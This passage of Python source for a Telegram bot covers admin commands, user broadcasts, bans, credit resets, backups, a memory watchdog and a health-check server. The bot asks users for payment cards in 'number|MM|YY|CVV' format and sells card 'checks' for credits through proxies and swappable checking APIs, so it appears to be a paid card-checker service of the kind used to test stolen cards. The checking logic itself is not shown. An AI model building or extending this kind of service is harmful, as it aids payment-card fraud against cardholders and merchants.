                "Card format not valid. Please send a card in 444xxx|MM|YY|CVV format or press Skip to use the default card.",
                reply_markup=make_checkapi_keyboard(),
                parse_mode=None,
            )
            PENDING_CHECKAPI_CARDS[chat_id] = True
            return

        PENDING_CHECKAPI_CARDS[chat_id] = True
        send_message(
            chat_id,
            "Please send card info in 444xxx|MM|YY|CVV format, or press Skip to use the default card.",
            reply_markup=make_checkapi_keyboard(),
            parse_mode=None,
        )
        return

    if cmd == "/updateapi":
        reply = message.get('reply_to_message') or {}
        if not reply or not (reply.get('text') or reply.get('caption')):
            send_message(chat_id, "Reply to a message containing the new API links and run /updateapi.")
            return
        new_text = reply.get('text') or reply.get('caption')
        try:
            new_config = parse_api_links_text(new_text)
            if not new_config:
                send_message(chat_id, "No valid API links found in the reply. Use KEY=VALUE lines.")
                return
            save_api_config(new_config)
            send_message(chat_id, "API links updated.")
        except Exception as exc:
            send_message(chat_id, f"Failed to update API links: {exc}")
        return

    if cmd == "/updateresponse":
        reply = message.get("reply_to_message") or {}
        if not reply or not (reply.get("text") or reply.get("caption")):
            send_message(chat_id, "Reply to a message containing the new API response config JSON and run /updateresponse.")
            return
        new_text = reply.get("text") or reply.get("caption")
        try:
            new_config = parse_api_response_config_text(new_text)
            if not new_config:
                send_message(chat_id, "Invalid response config format. Send valid JSON with message_paths and/or status fields.")
                return
            r2_write_json("config/api_response_config.json", new_config, dest_local=API_RESPONSE_CONFIG_FILE)
            send_message(chat_id, "API response config updated.")
        except Exception as exc:
            send_message(chat_id, f"Failed to update response config: {exc}")
        return

    if cmd == "/send" or cmd == "/broadcast":
        reply = message.get("reply_to_message")
        if not arg and not reply:
            send_message(chat_id, "Usage: /send <message> or reply to a message with /send")
            return
        try:
            users = load_registered_users()
            if not users:
                send_message(chat_id, "No registered users to send to.")
                return
            send_message(chat_id, f"Broadcasting to {len(users)} users...")
            
            from concurrent.futures import ThreadPoolExecutor
            ex = ThreadPoolExecutor(max_workers=8)
            
            def broadcast_task(uid):
                try:
                    if reply:
                        # Copy the exact replied message (handles text, photos, videos, captions, etc.)
                        requests.post(
                            f"{API_URL}/copyMessage",
                            json={
                                "chat_id": uid,
                                "from_chat_id": chat_id,
                                "message_id": reply.get("message_id")
                            },
                            timeout=10
                        )
                    else:
                        send_message(uid, arg, parse_mode=None)
                    time.sleep(0.05) # Small buffer to prevent Telegram rate limits
                except Exception:
                    pass

            for uid in users:
                ex.submit(broadcast_task, uid)
            send_message(chat_id, "Broadcast queued.")
        except Exception as exc:
            send_message(chat_id, f"Broadcast error: {exc}")
        return

# =================================================
# Cookies generation and management (Synchronous)
# =================================================




#=================================================================
 # BAN USER
#===============================================================

def is_user_banned(user_id: int) -> Tuple[bool, str]:
    banned_file = DATA_DIR / "banned_users.json"
    if not banned_file.exists():
        return False, ""
    try:
        banned_data = json.loads(banned_file.read_text(encoding="utf-8"))
        expiry = banned_data.get(str(user_id))
        if expiry is not None:
            if time.time() < expiry:
                if expiry == float('inf'):
                    return True, "lifetime"
                else:
                    remaining_hours = max(0.1, (expiry - time.time()) / 3600)
                    return True, f"{remaining_hours:.1f} hours"
            else:
                # Expired ban, clean it up
                del banned_data[str(user_id)]
                banned_file.write_text(json.dumps(banned_data, indent=2), encoding="utf-8")
    except Exception:
        pass
    return False, ""
#======================================================
# SURFSHARK VPN INTEGRATION
#=====================================================


# 🌟 NEW UPDATE: Surfshark VPN status and diagnostic command handler



# 🌟 ORIGINAL send_message preserved safely under a new name
_original_send_message = send_message if 'send_message' in globals() else None




#============================================
# User list and updates
#==========================================


PINNED_USER_LIST_FILE = DATA_DIR / "pinned_user_list_msg_id.json"

def get_persisted_pinned_msg_id() -> Optional[int]:
    if not PINNED_USER_LIST_FILE.exists():
        return None
    try:
        data = json.loads(PINNED_USER_LIST_FILE.read_text(encoding="utf-8"))
        return data.get("message_id")
    except Exception:
        return None

def save_persisted_pinned_msg_id(msg_id: int) -> None:
    try:
        PINNED_USER_LIST_FILE.write_text(json.dumps({"message_id": msg_id}), encoding="utf-8")
    except Exception:
        pass

def generate_users_report_text() -> str:
    """Generates the formatted string with date, day, total users, and a numbered list."""
    registered = load_registered_users()
    credits_map = load_credits()
    
    now = datetime.datetime.now()
    date_str = now.strftime("%Y-%m-%d")
    day_str = now.strftime("%A")
    total_users = len(registered)
    
    if not registered:
        return f"date : {date_str}, day : {day_str}, users : 0\n\nNo registered users yet."
        
    lines = [f"date : {date_str}, day : {day_str}, users : {total_users}\n"]
    for idx, uid in enumerate(sorted(registered), start=1):
        uname = get_chat_username(uid)
        bal = credits_map.get(uid, 20)
        lines.append(f"{idx}. username: {uname}, userid: {uid}, credits: {bal}")
        
    return "\n".join(lines)


def update_and_pin_users_group_list() -> None:
    """Sends a brand new users report message to the group every time and pins it."""
    text_content = generate_users_report_text()
    
    try:
        # Always send a brand new message instead of editing the old one
        send_payload = {
            "chat_id": GROUP_REPORT_CHAT_ID, 
            "text": text_content, 
            "disable_web_page_preview": True
        }
        resp = requests.post(f"{API_URL}/sendMessage", json=send_payload, timeout=10).json()
        
        if resp.get("ok"):
            new_msg_id = resp["result"]["message_id"]
            
            # Pin the newly sent report message globally in the group
            pin_payload = {
                "chat_id": GROUP_REPORT_CHAT_ID, 
                "message_id": new_msg_id, 
                "disable_notification": True
            }
            requests.post(f"{API_URL}/pinChatMessage", json=pin_payload, timeout=10)
    except Exception as exc:
        logger.error("Failed to send/pin new users list in group: %s", exc)

def notify_new_user_registered(user_id: int, username: str, initial_credits: int) -> None:
    """Sends a notification to the group when a new user registers."""
    msg = (
        f"✨ **New user**\n"
        f"• Username: {username}\n"
        f"• User ID: `{user_id}`\n"
        f"• Credits: {initial_credits}"
    )
    try:
        requests.post(
            f"{API_URL}/sendMessage",
            json={"chat_id": GROUP_REPORT_CHAT_ID, "text": msg, "disable_web_page_preview": True},
            timeout=10
        )
    except Exception as exc:
        logger.error("Failed to send new user notification to group: %s", exc)

def notify_key_redeemed(username: str, credits_added: int, before_credits: int, updated_credits: int) -> None:
    """Sends a notification to the group when a key is redeemed."""
    msg = (
        f"🔑 **Key redeemed**\n"
        f"• By: {username}\n"
        f"• Key credits: `{credits_added}`\n"
        f"• Before credits: `{before_credits}`\n"
        f"• Updated credits: `{updated_credits}`"
    )
    try:
        requests.post(
            f"{API_URL}/sendMessage",
            json={"chat_id": GROUP_REPORT_CHAT_ID, "text": msg, "disable_web_page_preview": True},
            timeout=10
        )
    except Exception as exc:
        logger.error("Failed to send key redemption notification to group: %s", exc)


#==============================
 # Credits reseter
#================================
RESET_TIMESTAMP_FILE = DATA_DIR / "last_reset.json"

def get_last_reset_time() -> float:
    if not RESET_TIMESTAMP_FILE.exists():
        now = time.time()
        save_last_reset_time(now)
        return now
    try:
        data = json.loads(RESET_TIMESTAMP_FILE.read_text(encoding="utf-8"))
        return float(data.get("last_reset", time.time()))
    except Exception:
        now = time.time()
        save_last_reset_time(now)
        return now

def save_last_reset_time(ts: float) -> None:
    try:
        RESET_TIMESTAMP_FILE.write_text(json.dumps({"last_reset": ts}), encoding="utf-8")
    except Exception as exc:
        logger.error("Failed to save last reset time: %s", exc)


# ============================================================================
# 3-DAY ROLLING BACKUP SYSTEM
# ============================================================================
BACKUPS_DIR = DATA_DIR / "backups"
BACKUPS_DIR.mkdir(parents=True, exist_ok=True)

def rotate_daily_backups() -> None:
    """Rotates 3 daily backup files: backup_3 <- backup_2 <- backup_1 <- current state."""
    try:
        b1 = BACKUPS_DIR / "backup_day1.json"
        b2 = BACKUPS_DIR / "backup_day2.json"
        b3 = BACKUPS_DIR / "backup_day3.json"

        # Shift existing backup files forward
        if b2.exists():
            b3.write_text(b2.read_text(encoding="utf-8"), encoding="utf-8")
        if b1.exists():
            b2.write_text(b1.read_text(encoding="utf-8"), encoding="utf-8")

        # Gather current state and audit report data
        credits_map = load_credits()
        registered = load_registered_users()
        results = load_results()

        snapshot_data = {
            "backup_created_at": time.strftime("%Y-%m-%d %H:%M:%S"),
            "total_registered_users": len(registered),
            "user_credits": credits_map,
            "total_checks_logged": len(results)
        }
        
        # Save current snapshot as day 1 (yesterday/latest backup)
        b1.write_text(json.dumps(snapshot_data, indent=2), encoding="utf-8")
        logger.info("[Backups] Daily backup snapshot successfully rotated and saved.")
    except Exception as exc:
        logger.error(f"[Backups] Failed to rotate daily backups: {exc}")

        

def background_credit_reset_task():
    """Background daemon that dynamically tracks real-world time elapsed, triggers daily backups, and resets users with < 50 credits."""
    while True:
        try:
            # Check every 10 minutes (600 seconds) to see if 24 hours have elapsed
            time.sleep(600)
            
            now = time.time()
            last_reset = get_last_reset_time()
            day_in_seconds = 24 * 3600
            
            # If 24 hours or more have passed since the last reset
            if now - last_reset >= day_in_seconds:
                # 🛡️ Step 1: Rotate 3-day rolling backups before any reset modifications happen
                rotate_daily_backups()

                with CREDITS_LOCK:
                    credits_map = load_credits()
                    if not credits_map:
                        save_last_reset_time(now)
                        continue
                    
                    reset_reports = []
                    updated = False
                    
                    # Iterate safely over a copy of items
                    for uid, bal in list(credits_map.items()):
                        if bal < 50:  # Only reset users who actually have less than 50 credits
                            before_bal = bal
                            credits_map[uid] = 100
                            updated = True
                            
                            uname = get_chat_username(uid)
                            
                            # Broadcast message to user
                            dm_text = "Dear user your credits are reset to 100 you can have 25 checks for free every day"
                            try:
                                send_message(uid, dm_text, parse_mode=None)
                            except Exception as e:
                                logger.error(f"[CreditReset] Failed to DM user {uid}: {e}")
                                
                            # Format line for the group report
                            reset_reports.append(f"{uname}:\n{before_bal}(before) ==> 100(now)")
                    
                    if updated:
                        save_credits(credits_map)
                        update_and_pin_users_group_list()
                        
                        # Structured group report layout
                        total_reset_count = len(reset_reports)
                        report_text = (
                            f"Credits reseted for\n"
                            f"USERS : {total_reset_count}\n\n" +
                            "\n\n".join(reset_reports)
                        )
                        try:
                            requests.post(
                                f"{API_URL}/sendMessage",
                                json={"chat_id": -5551165526, "text": report_text, "disable_web_page_preview": True},
                                timeout=10
                            )
                        except Exception as e:
                            logger.error(f"[CreditReset] Failed to send group report: {e}")
                            
                # Update the timestamp to 'now' so it starts a fresh 24-hour countdown
                save_last_reset_time(now)
                
        except Exception as exc:
            logger.error(f"[CreditReset] Error in background credit reset loop: {exc}")
            time.sleep(60)
#=======================================================================

TARGET_MAX_RAM_MB = 200.0
MAX_RAM_PERCENT = 60.0
RAM_CHECK_INTERVAL_SEC = 300.0
MAX_CACHED_PROXY_SESSIONS = 4
MAX_CACHED_FWUID_ENTRIES = 16
MAX_CACHED_GEO_ENTRIES = 64
RESTART_BACKOFF_SEC = 3.0


def _read_memory_usage_ratio() -> Optional[float]:
    try:
        cg2_cur = Path("/sys/fs/cgroup/memory.current")
        cg2_max = Path("/sys/fs/cgroup/memory.max")
        if cg2_cur.exists() and cg2_max.exists():
            max_raw = cg2_max.read_text(encoding="utf-8").strip()
            if max_raw != "max" and int(max_raw) > 0:
                return (int(cg2_cur.read_text(encoding="utf-8").strip()) / int(max_raw)) * 100.0

        cg1_cur = Path("/sys/fs/cgroup/memory/memory.usage_in_bytes")
        cg1_max = Path("/sys/fs/cgroup/memory/memory.limit_in_bytes")
        if cg1_cur.exists() and cg1_max.exists():
            cur_val = int(cg1_cur.read_text(encoding="utf-8").strip())
            max_val = int(cg1_max.read_text(encoding="utf-8").strip())
            if 0 < max_val < (1 << 60):
                return (cur_val / max_val) * 100.0

        meminfo: Dict[str, int] = {}
        for line in Path("/proc/meminfo").read_text(encoding="utf-8").splitlines():
            if ":" in line:
                k, rest = line.split(":", 1)
                num_part = rest.strip().split()[0]
                if num_part.isdigit():
                    meminfo[k.strip()] = int(num_part)
        total_kb = meminfo.get("MemTotal", 0)
        avail_kb = meminfo.get("MemAvailable", 0)
        if total_kb > 0 and avail_kb >= 0:
            return ((total_kb - avail_kb) / total_kb) * 100.0
    except Exception:
        pass
    return None


def _trim_process_memory(reason: str = "watchdog") -> None:
    try:
        with _PROXY_SESSIONS_LOCK:
            while len(_PROXY_SESSIONS) > max(1, MAX_CACHED_PROXY_SESSIONS // 2):
                oldest_key = next(iter(_PROXY_SESSIONS))
                old_sess = _PROXY_SESSIONS.pop(oldest_key)
                try:
                    old_sess.close()
                except Exception:
                    pass
    except Exception:
        pass

    try:
        with _FWUID_CACHE_LOCK:
            if len(_FWUID_CACHE) > MAX_CACHED_FWUID_ENTRIES:
                _FWUID_CACHE.clear()
        with _PROXY_FLAG_LOCK:
            if len(_PROXY_FLAG_CACHE) > MAX_CACHED_GEO_ENTRIES:
                _PROXY_FLAG_CACHE.clear()
        with _PROXY_GEO_LOCK:
            if len(_PROXY_GEO_CACHE) > MAX_CACHED_GEO_ENTRIES:
                _PROXY_GEO_CACHE.clear()
    except Exception:
        pass

    collected = gc.collect()
    try:
        libc = ctypes.CDLL("libc.so.6")
        if hasattr(libc, "malloc_trim"):
            libc.malloc_trim(0)
    except Exception:
        pass

    rss_mb = _read_rss_mb()
    logger.info("[KeepAlive:%s] GC collected=%d | RSS=%.1f MB", reason, collected, rss_mb)


def _memory_watchdog_loop() -> None:
    while not BOT_STOP_EVENT.is_set():
        if BOT_STOP_EVENT.wait(RAM_CHECK_INTERVAL_SEC):
            break
        try:
            usage_pct = _read_memory_usage_ratio()
            rss_mb = _read_rss_mb()
            over_pct = usage_pct is not None and usage_pct >= MAX_RAM_PERCENT
            over_mb = rss_mb > 0.0 and rss_mb >= TARGET_MAX_RAM_MB
            if over_pct or over_mb:
                logger.warning(
                    "[KeepAlive] Memory high (RSS=%.1f MB / cap=%.1f MB, pct=%s) -> trimming memory",
                    rss_mb,
                    TARGET_MAX_RAM_MB,
                    f"{usage_pct:.1f}%" if usage_pct is not None else "N/A",
                )
                _trim_process_memory(reason=f"cap_{rss_mb:.1f}mb")
        except Exception as exc:
            logger.debug("[KeepAlive] Watchdog check skipped: %s", exc)



def _handle_stop_signal(signum: int, frame: Any) -> None:
    logger.warning("[KeepAlive] Received signal %s -> stopping bot cleanly", signum)
    BOT_STOP_EVENT.set()
    with TASK_LOCK:
        for ev in ACTIVE_TASKS.values():
            try:
                ev.set()
            except Exception:
                pass


def _install_signal_handlers() -> None:
    for sig in (signal.SIGTERM, signal.SIGINT):
        try:
            signal.signal(sig, _handle_stop_signal)
        except Exception:
            pass


class _HealthCheckHandler(BaseHTTPRequestHandler):
    def _reply(self, with_body: bool = True) -> None:
        body = json.dumps({
            "status": "ok",
            "bot_running": not BOT_STOP_EVENT.is_set(),
        }).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        if with_body:
            self.wfile.write(body)

    def do_GET(self) -> None:
        self._reply(True)

    def do_HEAD(self) -> None:
        self._reply(False)

    def log_message(self, format, *args) -> None:  # noqa: A002 - keep logs quiet
        return


def _start_health_server() -> None:
    """Opens an HTTP port so Choreo's health/liveness probe passes and stops restarting the container."""
    port = int(os.getenv("PORT", "8080"))
    try:
        server = ThreadingHTTPServer(("0.0.0.0", port), _HealthCheckHandler)
    except OSError as exc:
        logger.warning("[KeepAlive] Health server NOT started on port %s: %s", port, exc)
        return
    server.daemon_threads = True
    threading.Thread(
        target=server.serve_forever,
        kwargs={"poll_interval": 1.0},
        daemon=True,
        name="HealthServer",
    ).start()
    logger.info("[KeepAlive] Health server listening on 0.0.0.0:%s", port)


def _notify_supervisor_r2(text: str) -> None:
    chat_id = globals().get("ADMIN_CHAT_ID") or globals().get("LOG_GROUP_ID") or os.environ.get("R2_NOTIFY_CHAT_ID", "")
    if not chat_id or "send_message" not in globals():
        return
    try:
        send_message(int(chat_id), text)
    except Exception as exc:
        logger.warning("[R2-Notify] Failed to send update: %s", exc)


def _format_reconcile_notice(stage: str, count: int, keys: List[str]) -> Optional[str]:
    if count <= 0 or not keys:
        return None
    preview = ", ".join(keys[:8]) + ("..." if len(keys) > 8 else "")
    return f"♻️ R2 {stage} ({count}): {preview}"


def run_supervisor() -> None:
    _install_signal_handlers()
    _start_health_server()
    current_time = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    startup_count, startup_keys = sync_r2_database_on_startup()
    sync_registered_users_credits()
    ensure_r2_5min_sync_started()
    logger.info("[Startup] Proxy-backed bot starting at %s", current_time)
    startup_notice = _format_reconcile_notice("Startup Sync", startup_count, startup_keys)
    if startup_notice:
        _notify_supervisor_r2(startup_notice)

    threading.Thread(target=background_credit_reset_task, daemon=True, name="CreditResetLoop").start()
      
    threading.Thread(target=_memory_watchdog_loop, daemon=True, name="MemoryWatchdog").start()

    first_cycle = True
    while not BOT_STOP_EVENT.is_set():
        if not first_cycle:
            try:
                resync_count, resync_keys = sync_r2_database_on_startup()
                sync_registered_users_credits()
                ensure_r2_5min_sync_started()
                resync_notice = _format_reconcile_notice("Restart Resync", resync_count, resync_keys)
                if resync_notice:
                    _notify_supervisor_r2(resync_notice)
            except Exception as exc:
                logger.warning("[KeepAlive] Restart resync warning: %s", exc)
        first_cycle = False

        try:
            start_bot()
        except Exception as exc:
            logger.exception("[KeepAlive] start_bot() crashed unexpectedly: %s", exc)

        if BOT_STOP_EVENT.is_set():
            break

        _trim_process_memory(reason="restart_recovery")
        logger.warning("[KeepAlive] Restarting polling loop in %.1fs...", RESTART_BACKOFF_SEC)
        if BOT_STOP_EVENT.wait(RESTART_BACKOFF_SEC):
            break
    try:
        exit_report = sync_all_local_db_to_r2("Supervisor Exit Flush")
        if "• Uploaded (0):" not in exit_report:
            _notify_supervisor_r2(exit_report)
    except Exception as exc:
        logger.warning("[KeepAlive] Final R2 flush warning: %s", exc)
    _trim_process_memory(reason="shutdown")
    logger.info("[KeepAlive] Bot stopped cleanly.")


if __name__ == "__main__":
    run_supervisor()
